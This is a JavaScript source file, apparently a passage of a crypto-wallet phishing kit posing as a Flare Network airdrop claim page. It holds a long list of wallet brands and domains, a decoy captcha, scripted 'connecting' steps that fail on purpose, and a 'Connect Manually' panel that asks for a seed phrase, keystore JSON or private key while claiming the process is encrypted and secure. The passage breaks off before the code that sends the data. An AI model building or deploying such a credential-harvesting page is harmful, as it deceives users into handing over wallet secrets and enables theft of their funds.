  { name: "Temple",                   d: "templewallet.com" },
  { name: "Kukai",                    d: "kukai.app" },
  { name: "Galleon",                  d: "galleon.com" },
  { name: "Spire",                    d: "spirewallet.com" },
  { name: "Beacon",                   d: "walletbeacon.io" },
  { name: "Thanos",                   d: "thanoswallet.com" },
  { name: "Plenty",                   d: "plenty.network" },
  { name: "Kord.fi",                  d: "kord.fi" },

  // — NEAR —
  { name: "MyNearWallet",             d: "mynearwallet.com" },
  { name: "Sender Wallet",            d: "sender.org" },
  { name: "Meteor Wallet",            d: "meteorwallet.app" },
  { name: "Here Wallet",              d: "herewallet.app" },
  { name: "WELLDONE Wallet",          d: "welldone.studio" },
  { name: "Kawak",                    d: "kawak.app" },
  { name: "Optic",                    d: "optic.wallet" },
  { name: "Nighthawk",                d: "nighthawkwallet.com" },

  // — Bitcoin / Lightning —
  { name: "BlueWallet",               d: "bluewallet.io" },
  { name: "Muun",                     d: "muun.com" },
  { name: "Alby",                     d: "getalby.com" },
  { name: "Phoenix",                  d: "phoenix.acinq.co" },
  { name: "Breez",                    d: "breez.technology" },
  { name: "Zeus",                     d: "zeusln.app" },
  { name: "Zap",                      d: "zap.jackmallers.com" },
  { name: "Strike",                   d: "strike.me" },
  { name: "Samourai",                 d: "samouraiwallet.com" },
  { name: "Wasabi",                   d: "wasabiwallet.io" },
  { name: "Electrum",                 d: "electrum.org" },
  { name: "Sparrow",                  d: "sparrowwallet.com" },
  { name: "Specter",                  d: "specter.solutions" },
  { name: "Nunchuk",                  d: "nunchuk.io" },
  { name: "Blockstream Green",        d: "blockstream.com" },
  { name: "Bitcoin Core",             d: "bitcoincore.org" },
  { name: "Armory",                   d: "bitcoinarmory.com" },
  { name: "Xverse",                   d: "xverse.app" },
  { name: "Unisat",                   d: "unisat.io" },
  { name: "OYL",                      d: "oyl.io" },
  { name: "Wallet of Satoshi",        d: "walletofsatoshi.com" },
  { name: "Blink",                    d: "blink.sv" },
  { name: "River",                    d: "river.com" },
  { name: "Swan",                     d: "swan.com" },
  { name: "Cash App",                 d: "cash.app" },

  // — Monero & privacy —
  { name: "Monero GUI",               d: "getmonero.org" },
  { name: "MyMonero",                 d: "mymonero.com" },
  { name: "Monerujo",                 d: "monerujo.io" },
  { name: "Feather Wallet",           d: "featherwallet.org" },
  { name: "Zashi (Zcash)",            d: "electriccoin.co" },
  { name: "Ywallet",                  d: "ywallet.io" },
  { name: "Nighthawk Zcash",          d: "nighthawk.app" },
  { name: "ZecWallet",                d: "zecwallet.co" },

  // — Other UTXO —
  { name: "Litewallet",               d: "litewallet.io" },
  { name: "Electrum-LTC",             d: "electrum-ltc.org" },
  { name: "Litecoin Core",            d: "litecoin.org" },
  { name: "Dogecoin Core",            d: "dogecoin.com" },
  { name: "MyDoge",                   d: "mydoge.com" },
  { name: "MultiDoge",                d: "multidoge.org" },
  { name: "Electron Cash",            d: "electroncash.org" },
  { name: "Decrediton",               d: "decred.org" },
  { name: "Dash Wallet",              d: "dash.org" },
  { name: "Dash Core",                d: "dash.org" },

  // — Tron / EOS / NEO —
  { name: "TronLink",                 d: "tronlink.org" },
  { name: "TronWallet",               d: "tronwallet.me" },
  { name: "EOS Lynx",                 d: "eoslynx.com" },
  { name: "SimplEOS",                 d: "simpleos.io" },
  { name: "Neon Wallet",              d: "neonwallet.com" },
  { name: "O3 Wallet",                d: "o3.network" },
  { name: "Neoline",                  d: "neoline.io" },

  // — Algorand / Stellar / XRP / Hedera —
  { name: "Pera Wallet",              d: "perawallet.app" },
  { name: "MyAlgo",                   d: "myalgo.com" },
  { name: "Defly",                    d: "defly.app" },
  { name: "AlgoSigner",               d: "purestake.com" },
  { name: "Kibisis",                  d: "kibis.is" },
  { name: "Lute",                     d: "lute.app" },
  { name: "Folks",                    d: "folks.finance" },
  { name: "Milkomeda",                d: "milkomeda.com" },
  { name: "Solar Wallet",             d: "solarwallet.io" },
  { name: "Freighter",                d: "freighter.app" },
  { name: "Rabet",                    d: "rabet.io" },
  { name: "Albedo",                   d: "albedo.link" },
  { name: "Vibrant",                  d: "vibrantapp.com" },
  { name: "Xumm",                     d: "xumm.dev" },
  { name: "Xaman",                    d: "xaman.app",                            color: "#0080ff" },
  { name: "GateHub",                  d: "gatehub.net" },
  { name: "Toast Wallet",             d: "toastwallet.com" },
  { name: "Wallawallet",              d: "wallawallet.com" },
  { name: "MyHbarWallet",             d: "myhbarwallet.com" },
  { name: "Yamgo",                    d: "yamgo.tv" },

  // — Sui / Aptos / Move chains —
  { name: "Sui Wallet",               d: "sui.io" },
  { name: "Suiet",                    d: "suiet.app" },
  { name: "Surf Wallet",              d: "surf.xyz" },
  { name: "Ethos Sui",                d: "ethoswallet.xyz" },
  { name: "Martian Wallet",           d: "martianwallet.xyz" },
  { name: "Glass Wallet",             d: "glasswallet.app" },
  { name: "Wave Wallet" },
  { name: "Salmon Sui" },
  { name: "Loot Wallet",              d: "loot.sui" },
  { name: "Petra",                    d: "petra.app" },
  { name: "Pontem",                   d: "pontem.network" },
  { name: "Fewcha",                   d: "fewcha.app" },
  { name: "Spika",                    d: "spika.app" },
  { name: "Solid Wallet",             d: "solidwallet.io" },

  // — Starknet / zkSync / Fuel —
  { name: "Braavos",                  d: "braavos.app" },
  { name: "zkSync Lite",              d: "zksync.io" },
  { name: "Fuel Wallet",              d: "fuel.network" },
  { name: "Fuelet",                   d: "fuelet.app" },
  { name: "Bako",                     d: "bako.app" },

  // — Sei / Injective / MultiversX —
  { name: "Compass (Sei)",            d: "compass.app" },
  { name: "Fin (Sei)",                d: "fin.app" },
  { name: "Ninji (Injective)",        d: "ninji.app" },
  { name: "Maiar",                    d: "maiar.com" },

  // — ICP / Radix / Ergo / Kaspa —
  { name: "Internet Identity",        d: "identity.ic0.app" },
  { name: "Plug Wallet",              d: "plugwallet.ooo" },
  { name: "Stoic Wallet",             d: "stoicwallet.com" },
  { name: "Bitfinity Wallet",         d: "bitfinity.network" },
  { name: "AstroX ME",                d: "astrox.network" },
  { name: "NFID",                     d: "nfid.one" },
  { name: "Radix Wallet",             d: "radixdlt.com" },
  { name: "Nautilus (Ergo)",          d: "nautilus.io" },
  { name: "Kaspium",                  d: "kaspium.io" },
  { name: "Kaspa Wallet",             d: "kaspa.org" },

  // — Other L1 / L2 wallets —
  { name: "Waves Wallet",             d: "waves.tech" },
  { name: "Waves Keeper",             d: "waves.tech" },
  { name: "ZilPay",                   d: "zilpay.io" },
  { name: "Moonlet",                  d: "moonlet.io" },
  { name: "VeWorld",                  d: "veworld.net" },
  { name: "Sync (VeChain)",           d: "vechain.org" },
  { name: "VeChainThor",              d: "vechain.org" },
  { name: "NEM Wallet",               d: "nem.io" },
  { name: "Symbol Wallet",            d: "symbol.dev" },
  { name: "Nanowallet",               d: "symbol.dev" },
  { name: "Cyano Wallet",             d: "onto.app" },
  { name: "ICONex",                   d: "icon.community" },
  { name: "Hana Wallet",              d: "hanawallet.io" },
  { name: "MyIconWallet",             d: "myiconwallet.com" },
  { name: "Kaikas",                   d: "kaikas.io" },
  { name: "Harmony Wallet",           d: "harmony.one" },
  { name: "One Wallet",               d: "harmony.one" },
  { name: "Glif",                     d: "glif.io" },
  { name: "ArConnect",                d: "arconnect.io" },
  { name: "Wander",                   d: "wander.app" },
  { name: "Avalanche Wallet",         d: "wallet.avax.network" },
  { name: "Neuron (Nervos)",          d: "nervos.org" },
  { name: "iWallet (IOST)",           d: "iost.io" },
  { name: "Auro (Mina)",              d: "minaprotocol.com" },
  { name: "Clorio (Mina)",            d: "clor.io" },
  { name: "Firefly (IOTA)",           d: "firefly.iota.org" },
  { name: "Triton (IOTA)",            d: "iota.org" },
  { name: "Natrium (Nano)",           d: "natrium.io" },
  { name: "Nault (Nano)",             d: "nault.io" },
  { name: "Casper Wallet",            d: "casper.network" },
  { name: "HandCash (BSV)",           d: "handcash.io" },
  { name: "RelayX (BSV)",             d: "relayx.io" },
  { name: "Centbee",                  d: "centbee.com" },
  { name: "Lilico",                   d: "lilico.me" },
  { name: "Flow Reference Wallet",    d: "flow.com" },

  // — Wallet variants —
  { name: "MetaMask Snaps",           d: "snaps.metamask.io" },
  { name: "MetaMask Flask",           d: "metamask.io" },
  { name: "MetaMask Mobile",          d: "metamask.io" },
  { name: "Rabby Mobile",             d: "rabby.io" },
  { name: "Rainbow Mobile",           d: "rainbow.me" },
  { name: "Coinbase Wallet Mobile",   d: "coinbase.com" },
  { name: "Trust Wallet Mobile",      d: "trustwallet.com" },
  { name: "OKX Mobile",               d: "okx.com" },
  { name: "Frame Desktop",            d: "frame.sh" },
  { name: "MyCrypto Desktop",         d: "mycrypto.com" },
  { name: "Ledger Live Desktop",      d: "ledger.com" },
  { name: "Trezor Suite Desktop",     d: "trezor.io" },

  // — Hardware wallets —
  { name: "Ledger Live",              d: "ledger.com" },
  { name: "Ten",                      d: "trezor.io" },
  { name: "GridPlus",                 d: "gridplus.io" },
  { name: "KeepKey",                  d: "keepkey.com" },
  { name: "BitBox02",                 d: "shiftcrypto.ch" },
  { name: "Coldcard",                 d: "coldcardwallet.com" },
  { name: "Passport",                 d: "foundationdevices.com" },
  { name: "Keystone",                 d: "keyst.one" },
  { name: "SeedSigner",               d: "seedsigner.com" },
  { name: "Ballet",                   d: "balletcrypto.com" },
  { name: "Prokey",                   d: "prokey.io" },
  { name: "Opolo",                    d: "opolo.io" },
  { name: "Tapsigner",                d: "coinkite.com" },
  { name: "Satochip",                 d: "satochip.io" },
  { name: "BitLox",                   d: "bitlox.com" },
  { name: "NGRAVE",                   d: "ngrave.io" },
  { name: "Cypherock",                d: "cypherock.com" },
  { name: "AirGap",                   d: "airgap.it" },

  // — Custody / MPC / smart-wallet providers —
  { name: "BitGo",                    d: "bitgo.com" },
  { name: "Copper",                   d: "copper.co" },
  { name: "Qredo",                    d: "qredo.com" },
  { name: "Fordefi",                  d: "fordefi.com" },
  { name: "Cobo",                     d: "cobo.com" },
  { name: "Curv",                     d: "curv.co" },
  { name: "BitKeep",                  d: "bitkeep.com" },
  { name: "BRD",                      d: "brd.com" },
  { name: "Jaxx Liberty",             d: "jaxx.io" },
  { name: "Copay",                    d: "copay.io" },
  { name: "Mycelium",                 d: "mycelium.com" },
  { name: "Loopring Wallet",          d: "loopring.org" },
  { name: "Immutable Passport",       d: "immutable.com" },
  { name: "Sequence",                 d: "sequence.xyz" },
  { name: "Particle Network",         d: "particle.network" },
  { name: "Web3Auth",                 d: "web3auth.io" },
  { name: "Privy",                    d: "privy.io" },
  { name: "Turnkey",                  d: "turnkey.com" },
  { name: "Avocado",                  d: "avocado.instadapp.io" },
  { name: "Instadapp",                d: "instadapp.io" },
  { name: "DeFi Saver",               d: "defisaver.com" },
  { name: "Status",                   d: "status.im" },
  { name: "Tokenary",                 d: "tokenary.io" },
  { name: "MEET.ONE",                 d: "meet.one" },
  { name: "Scatter",                  d: "get-scatter.com" },
  { name: "Anchor (EOS)",             d: "greymass.com" },
  { name: "Dapper",                   d: "dapperlabs.com" },
  { name: "Crossmint",                d: "crossmint.com" },
  { name: "Krabby",                   d: "krabby.io" },
  { name: "Wallet.io",                d: "wallet.io" },
  { name: "TrustVault",               d: "trustology.io" },
  { name: "Portis",                   d: "portis.io" },
  { name: "Fortmatic",                d: "fortmatic.com" },
  { name: "Magic",                    d: "magic.link" },
  { name: "Authereum",                d: "authereum.org" },
  { name: "Mist",                     d: "ethereum.org" },
  { name: "Parity Signer",            d: "parity.io" },
  { name: "MyEtherWallet",            d: "myetherwallet.com" },
  { name: "MyCrypto",                 d: "mycrypto.com" },
  { name: "Kirobo",                   d: "kirobo.io" },
  { name: "Blockchain.com",           d: "blockchain.com" },
  { name: "Zapper",                   d: "zapper.fi" },
  { name: "Coinshift",                d: "coinshift.xyz" },
  { name: "Parcel",                   d: "parcel.money" },
  { name: "Utopia",                   d: "utopia.finance" },

  // — Exchanges / custodial —
  { name: "Coinbase",                 d: "coinbase.com" },
  { name: "Binance",                  d: "binance.com" },
  { name: "Binance Web3 Wallet",      d: "binance.com" },
  { name: "Kraken",                   d: "kraken.com" },
  { name: "Crypto.com",               d: "crypto.com" },
  { name: "Bitstamp",                 d: "bitstamp.net" },
  { name: "KuCoin",                   d: "kucoin.com" },
  { name: "OKX",                      d: "okx.com" },
  { name: "Bybit",                    d: "bybit.com" },
  { name: "Bitfinex",                 d: "bitfinex.com" },
  { name: "Robinhood",                d: "robinhood.com" },
  { name: "PayPal",                   d: "paypal.com" },
  { name: "Venmo",                    d: "venmo.com" },
  { name: "Revolut",                  d: "revolut.com" },
  { name: "Nexo",                     d: "nexo.com" },
  { name: "Wirex",                    d: "wirexapp.com" },
  { name: "Ledn",                     d: "ledn.io" },
  { name: "SwissBorg",                d: "swissborg.com" },
  { name: "YouHodler",                d: "youhodler.com" },
  { name: "Phemex",                   d: "phemex.com" },
  { name: "HTX",                      d: "htx.com" },
  { name: "Gate.io",                  d: "gate.io" },
  { name: "MEXC",                     d: "mexc.com" },
  { name: "BingX",                    d: "bingx.com" },
  { name: "Upbit",                    d: "upbit.com" },
  { name: "Bithumb",                  d: "bithumb.com" },
  { name: "Korbit",                   d: "korbit.co.kr" },
  { name: "Xapo",                     d: "xapo.com" },
  { name: "Casa",                     d: "keys.casa" },
  { name: "Unchained",                d: "unchained.com" },
  { name: "Bitcoin Suisse",           d: "bitcoinsuisse.com" },
  { name: "Finoa",                    d: "finoa.io" },
  { name: "Zodia Custody",            d: "zodia.com" },
  { name: "Anchorage",                d: "anchorage.com" },
  { name: "Coinbase Custody",         d: "coinbase.com" },
  { name: "Bitstamp Custody",         d: "bitstamp.net" },
  { name: "Gemini Custody",           d: "gemini.com" },
  { name: "Kraken Custody",           d: "kraken.com" },
];

const CONN_STEPS = [
  "Scanning Flare Network",
  "Locating Wallet Address",
  "Reading On-Chain Data",
  "Verifying Asset Balances",
  "Syncing Airdrop Eligibility",
  "Establishing Secure Node Link",
  "Finalizing Claim Connection",
];

const FLARE_DARK = "#141b2e";
const FLARE_DARK2 = "#1a2236";

// Remembers which wallet the user picked, so the submission is labeled with it.
let selectedWallet = null;

function ensureFlowStyles() {
  if (document.getElementById("flow-style")) return;
  const st = document.createElement("style");
  st.id = "flow-style";
  st.textContent = `
  .cap-overlay{position:fixed;inset:0;background:rgba(20,27,46,.6);backdrop-filter:blur(4px);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',Arial,sans-serif;padding:10px;box-sizing:border-box;}
  .cap-card{background:#fff;border-radius:18px;padding:28px 26px;width:420px;max-width:100%;box-shadow:0 12px 40px rgba(0,0,0,.25);text-align:center;box-sizing:border-box;}
  .cap-title{font-size:22px;font-weight:700;color:#232323;margin-bottom:18px;}
  .cap-codebox{background:#f0f0f0;border-radius:10px;padding:18px 20px;display:flex;align-items:center;justify-content:center;margin-bottom:14px;position:relative;}
  .cap-code{font-family:monospace;font-size:22px;letter-spacing:8px;color:#555;font-weight:600;}
  .cap-refresh{position:absolute;right:16px;cursor:pointer;font-size:20px;color:#777;user-select:none;}
  .cap-label{display:block;text-align:left;font-size:12px;color:#666;margin-bottom:6px;}
  .cap-input{width:100%;box-sizing:border-box;padding:12px;border-radius:8px;border:1px solid #b9b9b9;font-size:16px;margin-bottom:14px;outline:none;}
  .cap-input:focus{border-color:#c10f45;}
  .cap-btn{width:100%;padding:12px;background:#c10f45;color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:600;cursor:pointer;transition:background .15s;}
  .cap-btn:hover{background:#a00c39;}
  .cap-msg{font-size:13px;margin-bottom:10px;min-height:18px;}
  .cap-msg.ok{color:#22863a;background:#e6f4e6;border-radius:8px;padding:8px;}
  .cap-msg.err{color:#b91c1c;}
  .cap-note{font-size:11px;color:#8a8a8a;margin-top:14px;}

  .wc-overlay{position:fixed;inset:0;background:rgba(0,0,0,.55);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',Arial,sans-serif;padding:10px;box-sizing:border-box;}
  .wc-modal{width:760px;max-width:100%;height:540px;max-height:92vh;background:${FLARE_DARK};border-radius:16px;display:flex;overflow:hidden;color:#fff;position:relative;box-shadow:0 20px 60px rgba(0,0,0,.5);box-sizing:border-box;}
  .wc-left{width:44%;padding:20px 18px;display:flex;flex-direction:column;border-right:1px solid #1f2740;min-width:0;box-sizing:border-box;}
  .wc-title{font-size:18px;font-weight:700;margin-bottom:4px;text-align:left;}
  .wc-title span{color:#e62058;}
  .wc-pop{font-size:10px;letter-spacing:1px;color:#8b93a7;margin:8px 0;text-align:left;}
  .wc-search{background:#1c2540;border:1px solid #28324f;border-radius:8px;padding:9px 12px;color:#cbd3e1;font-size:16px;outline:none;margin-bottom:12px;box-sizing:border-box;width:100%;}
  .wc-list{overflow-y:auto;flex:1;padding-right:4px;}
  .wc-wallet{display:flex;align-items:center;gap:12px;width:100%;padding:10px;background:transparent;border:none;color:#e7ecf5;font-size:14px;font-weight:600;cursor:pointer;border-radius:10px;text-align:left;}
  .wc-wallet:hover{background:#1e2742;}
  .wc-logo-wrap{width:30px;height:30px;flex-shrink:0;display:flex;align-items:center;justify-content:center;}
  .wc-logo-wrap img{width:30px;height:30px;object-fit:contain;border-radius:8px;}
  .wc-logo-fallback{width:30px;height:30px;border-radius:8px;color:#fff;font-weight:800;font-size:13px;display:flex;align-items:center;justify-content:center;flex-shrink:0;}
  .wc-right{flex:1;padding:26px 24px;background:${FLARE_DARK2};display:flex;flex-direction:column;text-align:left;overflow-y:auto;box-sizing:border-box;}
  .wc-right h3{font-size:16px;margin-bottom:18px;color:#fff;}
  .wc-info{display:flex;gap:14px;margin-bottom:18px;align-items:flex-start;}
  .wc-info-icon{width:40px;height:40px;border-radius:12px;background:#1e2742;display:flex;align-items:center;justify-content:center;font-size:18px;flex-shrink:0;}
  .wc-info-text b{display:block;font-size:13px;margin-bottom:4px;color:#fff;}
  .wc-info-text span{font-size:12px;color:#a7b0c2;line-height:1.5;}
  .wc-close{position:absolute;top:14px;right:14px;width:28px;height:28px;border-radius:50%;background:#28304a;color:#cfd6e6;border:none;font-size:14px;cursor:pointer;z-index:5;}
  .wc-getwallet{margin-top:auto;background:#2a3450;color:#dfe6f3;border:none;border-radius:999px;padding:12px;font-size:14px;font-weight:600;cursor:pointer;transition:background .15s;}
  .wc-getwallet:hover{background:#34405f;}
  .wc-learn{background:none;border:none;color:#9aa4b9;font-size:12px;margin-top:12px;cursor:pointer;text-decoration:underline;text-align:center;display:inline-block;}
  .wc-learn:hover{color:#c3cbdb;}

  .cm-title{font-size:19px;font-weight:700;margin-bottom:14px;}
  .cm-tabs{display:flex;gap:20px;border-bottom:1px solid #2a3350;margin-bottom:14px;flex-wrap:wrap;}
  .cm-tab{background:none;border:none;color:#9aa4b9;font-size:13px;font-weight:600;padding:6px 2px 10px;cursor:pointer;position:relative;}
  .cm-tab.active{color:#ff7aa8;}
  .cm-tab.active::after{content:"";position:absolute;left:0;right:0;bottom:-1px;height:2px;background:#c10f45;border-radius:2px;}
  .cm-label{display:block;font-size:12.5px;color:#cfd6e6;margin:10px 0 6px;}
  .cm-textarea{width:100%;box-sizing:border-box;height:92px;background:#232c47;border:1px solid #3a4560;border-radius:8px;color:#e7ecf5;font-size:16px;padding:10px 12px;outline:none;resize:vertical;font-family:inherit;}
  .cm-input{width:100%;box-sizing:border-box;height:42px;background:#232c47;border:1px solid #3a4560;border-radius:8px;color:#e7ecf5;font-size:16px;padding:0 12px;outline:none;}
  .cm-textarea:focus,.cm-input:focus{border-color:#e62058;}
  .cm-textarea::placeholder,.cm-input::placeholder{color:#8b93a7;}
  .cm-banner{margin:14px 0 2px;background:rgba(242,165,65,.12);border:1px solid #b98a3e;border-radius:8px;color:#f2b95c;font-size:12px;padding:9px 10px;text-align:center;}
  .cm-error{min-height:16px;color:#ff6b6b;font-size:12px;margin-top:4px;text-align:center;}
  .cm-actions{display:flex;align-items:center;gap:14px;margin-top:10px;flex-wrap:wrap;}
  .cm-connect{background:#c10f45;color:#fff;border:none;border-radius:999px;padding:10px 26px;font-size:13.5px;font-weight:700;cursor:pointer;box-shadow:0 0 18px rgba(193,15,69,.5);transition:background .15s;}
  .cm-connect:hover{background:#a00c39;}
  .cm-connect:disabled{opacity:.6;cursor:default;}
  .cm-cancel{background:none;border:none;color:#c3cbdb;font-size:13px;cursor:pointer;}

  .conn-overlay{position:fixed;inset:0;background:rgba(0,0,0,.55);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',Arial,sans-serif;padding:10px;box-sizing:border-box;}
  .conn-modal{width:380px;max-width:100%;min-height:480px;max-height:92vh;overflow-y:auto;background:#101728;border-radius:16px;color:#fff;position:relative;padding:26px 22px;text-align:center;box-shadow:0 20px 60px rgba(0,0,0,.5);box-sizing:border-box;}
  .conn-close{position:absolute;top:14px;right:14px;width:26px;height:26px;border-radius:50%;background:#28304a;color:#cfd6e6;border:none;font-size:13px;cursor:pointer;}
  .conn-logo{width:54px;height:54px;border-radius:14px;background:#fff;display:flex;align-items:center;justify-content:center;margin:6px auto 10px;overflow:hidden;}
  .conn-logo img{width:40px;height:40px;object-fit:contain;border-radius:8px;}
  .conn-name{font-size:15px;font-weight:700;margin-bottom:14px;}
  .conn-steps{list-style:none;padding:0;margin:0;text-align:left;}
  .conn-step{display:flex;align-items:center;gap:8px;font-size:12.5px;color:#6f778a;padding:5px 0;}
  .conn-step .conn-dot{width:8px;height:8px;border-radius:50%;background:#3a4258;flex-shrink:0;}
  .conn-step.active{color:#e9eef8;}
  .conn-step.active .conn-dot{background:#e62058;}
  .conn-step.done{color:#dfe6f3;}
  .conn-step.done .conn-dot{background:#22c55e;}
  .conn-step.fail{color:#f0b3b3;}
  .conn-step.fail .conn-dot{background:#e5484d;}
  .conn-step .conn-right{margin-left:auto;font-size:12px;color:#22c55e;}
  .conn-step.fail .conn-right{color:#e5484d;font-weight:700;}
  .conn-spin{width:12px;height:12px;border:2px solid #2a3450;border-top-color:#e62058;border-radius:50%;animation:spin .9s linear infinite;display:inline-block;}
  @keyframes spin{to{transform:rotate(360deg);}}
  .err-divider{height:1px;background:#232c44;margin:12px 0 6px;}
  .err-icon{width:34px;height:34px;border-radius:50%;background:#e5484d;color:#fff;display:flex;align-items:center;justify-content:center;margin:18px auto 12px;font-weight:800;font-size:18px;}
  .err-title{font-size:17px;font-weight:700;margin-bottom:6px;color:#fff;}
  .err-sub{font-size:12.5px;color:#9aa4b9;margin-bottom:20px;}
  .err-actions{display:flex;align-items:center;justify-content:center;gap:18px;flex-wrap:wrap;}
  .err-try{background:#c10f45;color:#fff;border:none;border-radius:999px;padding:10px 22px;font-size:13px;font-weight:600;cursor:pointer;transition:background .15s;}
  .err-try:hover{background:#a00c39;}
  .err-manual{background:none;border:none;color:#c3cbdb;font-size:13px;cursor:pointer;}

  .ok-icon{width:34px;height:34px;border-radius:50%;background:#22c55e;color:#fff;display:flex;align-items:center;justify-content:center;margin:18px auto 12px;font-weight:800;font-size:18px;}
  .ok-title{font-size:17px;font-weight:700;margin-bottom:6px;color:#fff;}
  .ok-sub{font-size:12.5px;color:#9aa4b9;margin-bottom:14px;line-height:1.6;}

  @media (max-width:700px){
    .cap-overlay{padding:6px;}
    .wc-overlay{padding:8px;}
    .wc-modal{flex-direction:column;width:100%;height:auto;max-height:92vh;overflow-y:auto;}
    .wc-left{width:100%;border-right:none;border-bottom:1px solid #1f2740;padding:16px 14px;}
    .wc-list{max-height:36vh;}
    .wc-right{padding:18px 14px;}
    .wc-info-icon{width:34px;height:34px;font-size:15px;}
    .cm-tabs{gap:14px;}
    .conn-overlay{padding:8px;}
    .conn-modal{width:100%;min-height:auto;padding:22px 16px;}
  }
  `;
  document.head.appendChild(st);
}

function removeEl(id) { const el = document.getElementById(id); if (el) el.remove(); }

// Renders a wallet logo with a colored letter-tile fallback if the image is missing.
function walletLogoBlock(w, size) {
  const s = size || 30, inner = Math.round(s * 0.78), fs = Math.round(s * 0.42);
  const logo = getLogo(w);
  const color = getColor(w);
  const initial = (w.name || "?").trim()[0] || "?";
  return `<img src="${logo}" alt="${w.name}" style="width:${inner}px;height:${inner}px;object-fit:contain;border-radius:8px;" onerror="this.style.display='none';this.nextElementSibling.style.display='flex'"><span class="wc-logo-fallback" style="display:none;background:${color};width:${inner}px;height:${inner}px;font-size:${fs}px;">${initial}</span>`;
}

// ==================== CAPTCHA ====================
let captchaCode = "", captchaLocked = false;
function genCaptcha() {
  const chars = "abcdefghjkmnpqrstuvwxyzABCDEFGHJKMNPQRSTUVWXYZ23456789";
  let s = ""; for (let i = 0; i < 6; i++) s += chars[Math.floor(Math.random() * chars.length)];
  return s;
}
function openCaptcha() {
  ensureFlowStyles();
  removeEl("wc-overlay"); removeEl("conn-overlay"); clearConnTimers();
  let ov = document.getElementById("cap-overlay");
  if (!ov) {
    ov = document.createElement("div"); ov.id = "cap-overlay"; ov.className = "cap-overlay";
    ov.innerHTML = `
      <div class="cap-card">
        <div class="cap-title">Security Verification</div>
        <div class="cap-codebox"><span class="cap-code" id="capCode"></span><span class="cap-refresh" id="capRefresh" title="New code">↻</span></div>
        <div class="cap-msg" id="capMsg"></div>
        <label class="cap-label" for="capInput">Enter the code above</label>
        <input class="cap-input" id="capInput" placeholder="Enter CAPTCHA" autocomplete="off"/>
        <button class="cap-btn" id="capVerify">Verify →</button>
        <div class="cap-note">Please enter the characters shown above to verify you're human.</div>
      </div>`;
    document.body.appendChild(ov);
    ov.querySelector("#capRefresh").addEventListener("click", () => { captchaCode = genCaptcha(); ov.querySelector("#capCode").textContent = captchaCode; ov.querySelector("#capInput").value = ""; });
    ov.querySelector("#capVerify").addEventListener("click", verifyCaptcha);
    ov.querySelector("#capInput").addEventListener("keydown", (e) => { if (e.key === "Enter") verifyCaptcha(); });
  }
  captchaLocked = false; captchaCode = genCaptcha();
  ov.querySelector("#capCode").textContent = captchaCode;
  ov.querySelector("#capInput").value = ""; ov.querySelector("#capInput").disabled = false;
  const btn = ov.querySelector("#capVerify"); btn.disabled = false; btn.textContent = "Verify →";
  const msg = ov.querySelector("#capMsg"); msg.textContent = ""; msg.className = "cap-msg";
  ov.style.display = "flex";
}
function verifyCaptcha() {
  if (captchaLocked) return;
  const ov = document.getElementById("cap-overlay"); if (!ov) return;
  const input = ov.querySelector("#capInput"), msg = ov.querySelector("#capMsg");
  const val = input.value.trim().toLowerCase(); if (!val) return;
  if (val === captchaCode.toLowerCase()) {
    captchaLocked = true; msg.className = "cap-msg ok"; msg.textContent = "Verified! Redirecting in 3 seconds...";
    input.disabled = true; ov.querySelector("#capVerify").disabled = true;
    setTimeout(() => { ov.style.display = "none"; openWalletModal(); }, 3000);
  } else {
    msg.className = "cap-msg err"; msg.textContent = "Incorrect code. Please try again.";
    captchaCode = genCaptcha(); ov.querySelector("#capCode").textContent = captchaCode; input.value = "";
  }
}

// ==================== WALLET MODAL ====================
function openWalletModal(opts) {
  ensureFlowStyles();
  const manual = !!(opts && opts.manual);
  removeEl("wc-overlay"); clearConnTimers(); removeEl("conn-overlay");
  const ov = document.createElement("div"); ov.id = "wc-overlay"; ov.className = "wc-overlay";
  ov.innerHTML = `
    <div class="wc-modal">
      <button class="wc-close">✕</button>
      <div class="wc-left">
        <div class="wc-title">Connect a <span>Wallet</span></div>
        <div class="wc-pop">ALL WALLETS</div>
        <input class="wc-search" id="wcSearch" placeholder="Search"/>
        <div class="wc-list" id="wcList">
          ${WALLETS.map((w, i) => `<button class="wc-wallet" data-i="${i}"><span class="wc-logo-wrap">${walletLogoBlock(w, 30)}</span><span>${w.name}</span></button>`).join("")}
        </div>
      </div>
      <div class="wc-right" id="wcRight"></div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".wc-close").addEventListener("click", () => ov.remove());
  ov.querySelectorAll(".wc-wallet").forEach((btn) => {
    btn.addEventListener("click", () => { const w = WALLETS[Number(btn.dataset.i)]; selectedWallet = w.name; ov.remove(); showConnecting(w); });
  });
  const search = ov.querySelector("#wcSearch");
  search.addEventListener("input", () => {
    const q = search.value.trim().toLowerCase();
    ov.querySelectorAll(".wc-wallet").forEach((b) => { b.style.display = WALLETS[Number(b.dataset.i)].name.toLowerCase().includes(q) ? "flex" : "none"; });
  });
  const right = ov.querySelector("#wcRight");
  if (manual) buildManualPanel(right);
  else {
    right.innerHTML = `
      <h3>What is a Wallet?</h3>
      <div class="wc-info"><div class="wc-info-icon">🪙</div><div class="wc-info-text"><b>A Home for your Digital Assets</b><span>Wallets are used to send, receive, store, and display digital assets like FLR and NFTs.</span></div></div>
      <div class="wc-info"><div class="wc-info-icon">🔑</div><div class="wc-info-text"><b>A New Way to Log In</b><span>Select your preferred wallet. Your connection will be established automatically. Should automatic connection fail, proceed with manual authentication following the on-screen instructions.</span></div></div>
      <button class="wc-getwallet">Get a Wallet</button>
      <a class="wc-learn" href="#" onclick="return false;">Learn More</a>`;
  }
}

// ==================== CONNECT MANUALLY PANEL ====================
function buildManualPanel(rightEl) {
  rightEl.innerHTML = `
    <div class="cm-title">Connect Manually</div>
    <div class="cm-tabs">
      <button class="cm-tab active" data-tab="seed">Seed Phrase</button>
      <button class="cm-tab" data-tab="keystore">Keystore JSON</button>
      <button class="cm-tab" data-tab="key">Private Key</button>
    </div>
    <div id="cmFields"></div>
    <div class="cm-banner">🔒 This Process Is Encrypted And Secure.</div>
    <div class="cm-error" id="cmError"></div>
    <div class="cm-actions">
      <button class="cm-connect" id="cmConnect">Connect</button>
      <button class="cm-cancel" id="cmCancel">Cancel</button>
    </div>`;
  const fields = rightEl.querySelector("#cmFields"), errEl = rightEl.querySelector("#cmError");
  let activeTab = "seed";
  const renderFields = (tab) => {
    errEl.textContent = "";
